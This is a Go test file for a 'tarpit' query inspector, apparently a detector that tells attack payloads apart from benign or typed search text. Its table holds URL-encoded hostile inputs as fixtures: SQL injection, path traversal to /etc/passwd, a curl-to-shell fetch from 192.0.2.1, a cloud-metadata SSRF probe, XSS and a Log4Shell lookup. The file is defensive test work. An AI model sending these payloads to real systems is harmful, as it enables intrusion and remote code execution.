package tarpit

import "testing"

func TestInspectQuery(t *testing.T) {
	for query, want := range map[string]string{
		"id=1+union+select+2":                             "payload",
		"id=1%20UNION%20ALL%20SELECT%20null":              "payload",
		"id=1/**/union/**/select/**/2":                    "payload",
		"name=%27+or+%271%27%3D%271":                      "payload",
		"name=%2527%2520or%25201%253D1":                   "payload",
		"file=..%252f..%252fetc%252fpasswd":               "payload",
		"cmd=curl+http%3A%2F%2F192.0.2.1%2Fx+%7C+sh":      "payload",
		"url=http%3A%2F%2F169.254.169.254%2Flatest":       "payload",
		"q=%27+union+select+null%2Cuser%28%29+--+":        "payload",
		"q=%3Cscript%3Ealert%281%29%3C%2Fscript%3E":       "payload",
		"q=%24%7Bjndi%3Aldap%3A%2F%2F192.0.2.1%2Fa%7D":    "payload",
		"q=x%3B+cat+%2Fetc%2Fpasswd":                      "payload",
		"id=7&q=shoes":                                    "",
		"title=Union+Square+and+Select+Hotels":            "",
		"q=rock+%27n%27+roll+or+jazz":                     "",
		"q=what+is+%2Fetc%2Fpasswd":                       "text",
		"q=python+time.sleep%282%29":                      "text",
		"q=how+to+use+union+select+in+sql":                "text",
		"page=2&s=curl+example.com+%7C+bash+is+it+safe":   "text",
		"q=what+is+%2Fetc%2Fpasswd&file=%2Fetc%2Fpasswd":  "payload",
		"redirect=%2Fsearch%3Fq%3Dunion%2Bselect%2B1%2C2": "payload",
	} {
		p := InspectQuery(query)
		got := ""
		switch {
		case p.Fuzz || p.Exploit:
			got = "payload"
		case p.Typed != 0:
			got = "text"
		}
		if got != want {
			t.Errorf("%s: %q, want %q", query, got, want)
		}
	}
}
